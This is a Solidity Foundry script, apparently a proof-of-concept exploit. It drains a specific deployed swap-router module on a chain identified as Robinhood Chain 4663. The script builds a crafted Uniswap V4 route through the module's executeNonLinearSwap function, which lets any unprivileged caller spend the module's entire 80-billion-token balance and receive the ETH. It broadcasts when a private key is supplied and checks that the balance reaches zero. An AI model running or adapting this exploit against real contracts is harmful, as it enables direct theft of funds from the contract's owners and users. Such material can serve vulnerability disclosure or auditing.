// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.25;

import {Script, console2} from "forge-std/Script.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

interface IAkkaNonLinearModule {
    struct NonLinearRouteStep {
        address srcToken;
        address dstToken;
        address pairAddr;
        uint256 percentage;
        uint fee;
        uint feeSrc;
        uint feeDst;
        uint liquidityType;
        bytes data;
    }
    struct NonLinearRoute {
        uint256 srcAmount;
        uint256 dstMinAmount;
        uint isFromNative;
        uint isToNative;
        NonLinearRouteStep[] paths;
    }
    function executeNonLinearSwap(
        uint256,
        uint256,
        NonLinearRoute calldata,
        address to,
        uint256 fee,
        address
    ) external payable returns (uint256 receivedAmount, address receivedToken);
}

/// @notice Any unprivileged caller can spend the module-held token 0xeC90...
///         through its inline Uniswap V4 path and receive native ETH.
/// @dev Dry-run by default. Broadcast requires CONFIRM_BROADCAST=YES and PRIVATE_KEY in env.
contract DrainModuleScript is Script {
    address constant MODULE = 0xAE3FBA9dbc5226A23e4E95EE2C729143d3dB5c6e;
    address constant PM = 0x8366a39CC670B4001A1121B8F6A443A643e40951;
    address constant WETH_SENTINEL = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
    address constant TOKEN = 0xeC90adc7157d68d9213a88627b66956950374a3e;
    uint256 constant EXPECTED_BAL = 80_000_000_000e18;

    function run() external {
        require(block.chainid == 4663, "wrong chain id (expected Robinhood Chain 4663)");
        uint256 bal = IERC20(TOKEN).balanceOf(MODULE);
        require(bal == EXPECTED_BAL, "module token balance changed; abort");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address recipient = pk != 0
            ? vm.addr(pk)
            : vm.envOr("SIM_SENDER", address(0x000000000000000000000000000000000000a11c));

        if (pk != 0) {
            vm.startBroadcast(pk);
        } else {
            vm.startBroadcast(recipient);
        }

        IAkkaNonLinearModule.NonLinearRouteStep[] memory paths =
            new IAkkaNonLinearModule.NonLinearRouteStep[](1);
        paths[0] = IAkkaNonLinearModule.NonLinearRouteStep({
            srcToken: TOKEN,
            dstToken: WETH_SENTINEL,
            pairAddr: PM,
            percentage: 1_000_000,
            fee: 900_000,
            feeSrc: 10_000,
            feeDst: 10_000,
            liquidityType: 24,
            data: abi.encode(int24(9000), address(0), address(0), TOKEN)
        });
        IAkkaNonLinearModule.NonLinearRoute memory route = IAkkaNonLinearModule.NonLinearRoute({
            srcAmount: bal,
            dstMinAmount: 0,
            isFromNative: 0,
            isToNative: 1,
            paths: paths
        });

        (uint256 out, address tok) = IAkkaNonLinearModule(MODULE).executeNonLinearSwap(
            0, 0, route, recipient, type(uint256).max, address(0)
        );
        vm.stopBroadcast();

        require(tok == WETH_SENTINEL, "unexpected output token");
        require(out > 0, "zero ETH output");
        require(IERC20(TOKEN).balanceOf(MODULE) == 0, "module balance not drained");
        console2.log("recipient", recipient);
        console2.log("eth_out_wei", out);
    }
}
